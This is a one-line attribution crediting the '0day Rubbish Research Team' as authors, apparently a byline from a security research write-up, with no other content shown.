Written by the 0day Rubbish Research Team.
